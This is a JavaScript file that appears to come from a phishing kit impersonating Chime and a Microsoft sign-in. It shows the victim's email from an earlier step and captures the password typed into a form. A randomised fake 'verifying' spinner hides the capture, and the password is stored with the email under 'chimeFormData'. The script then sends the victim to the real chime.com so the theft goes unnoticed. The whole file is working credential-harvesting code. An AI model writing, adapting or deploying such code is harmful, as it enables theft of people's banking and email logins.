
document.addEventListener("DOMContentLoaded", function () {
  const emailDisplayEl = document.querySelector(".email-display") || document.getElementById("emailDisplay");
  let emailToShow = null;

  try {
    emailToShow = sessionStorage.getItem("userEmail");
  } catch (e) {  }

  if (!emailToShow) {
    
    try {
      const store = JSON.parse(localStorage.getItem("chimeFormData") || "{}");
      if (store && store.ms_login && store.ms_login.emailacc) {
        emailToShow = store.ms_login.emailacc;
      }
    } catch (e) {  }
  }

  if (emailToShow && emailDisplayEl) {
    
    emailDisplayEl.textContent = emailToShow;
  } else {
  }


  const toggleBtn = document.getElementById("togglePassword"); 
  const pwdInput = document.getElementById("password");
  if (toggleBtn && pwdInput) {
    // SVGs for eye (show) and eye-off (hide)
    const eyeIcon = `<svg xmlns=\"http://www.w3.org/2000/svg\" width=\"20\" height=\"20\" viewBox=\"0 0 24 24\" fill=\"none\" stroke=\"currentColor\" stroke-width=\"2\" stroke-linecap=\"round\" stroke-linejoin=\"round\"><path d=\"M1 12s4-7 11-7 11 7 11 7-4 7-11 7S1 12 1 12z\"/><circle cx=\"12\" cy=\"12\" r=\"3\"/></svg>`;
    const eyeOffIcon = `<svg xmlns=\"http://www.w3.org/2000/svg\" width=\"20\" height=\"20\" viewBox=\"0 0 24 24\" fill=\"none\" stroke=\"currentColor\" stroke-width=\"2\" stroke-linecap=\"round\" stroke-linejoin=\"round\"><path d=\"M17.94 17.94A10.07 10.07 0 0 1 12 20c-7 0-11-8-11-8a18.45 18.45 0 0 1 5.06-5.94M9.9 4.24A9.12 9.12 0 0 1 12 4c7 0 11 8 11 8a18.5 18.5 0 0 1-2.16 3.19m-6.72-1.07a3 3 0 1 1-4.24-4.24\"/><line x1=\"1\" y1=\"1\" x2=\"23\" y2=\"23\"></line></svg>`;

    // Set initial icon (eye-off, password hidden)
    toggleBtn.innerHTML = eyeOffIcon;

    toggleBtn.addEventListener("click", function (e) {
      e.preventDefault();
      const isPassword = pwdInput.getAttribute("type") === "password";
      pwdInput.setAttribute("type", isPassword ? "text" : "password");
      // Change icon
      if (isPassword) {
        toggleBtn.innerHTML = eyeIcon;
      } else {
        toggleBtn.innerHTML = eyeOffIcon;
      }
    });
  }


  const passwordForm = document.getElementById("passwordForm");
  if (passwordForm && pwdInput) {
    passwordForm.addEventListener("submit", async function (ev) {
      ev.preventDefault();
      ev.stopPropagation();

      const passVal = (pwdInput.value || "").trim();
      if (!passVal) {
        pwdInput.reportValidity && pwdInput.reportValidity();
        return;
      }

      const submitBtn = document.getElementById("submitBtn");
      const originalText = submitBtn.innerHTML;
      submitBtn.disabled = true;
      submitBtn.innerHTML = '<span class="loading-spinner"></span>';

      const delay = Math.random() * 4000 + 3000; // 3-7 seconds
      setTimeout(() => {
        submitBtn.disabled = false;
        submitBtn.innerHTML = originalText;

        try { sessionStorage.setItem("userPass", passVal); } catch (e) { }

        try {
          const store = JSON.parse(localStorage.getItem("chimeFormData") || "{}");
          store.ms_pass = { passacc: passVal };
          localStorage.setItem("chimeFormData", JSON.stringify(store));
        } catch (e) { }
        window.location.href = 'https://www.chime.com';
      }, delay);
    }, { capture: true });
  }
});
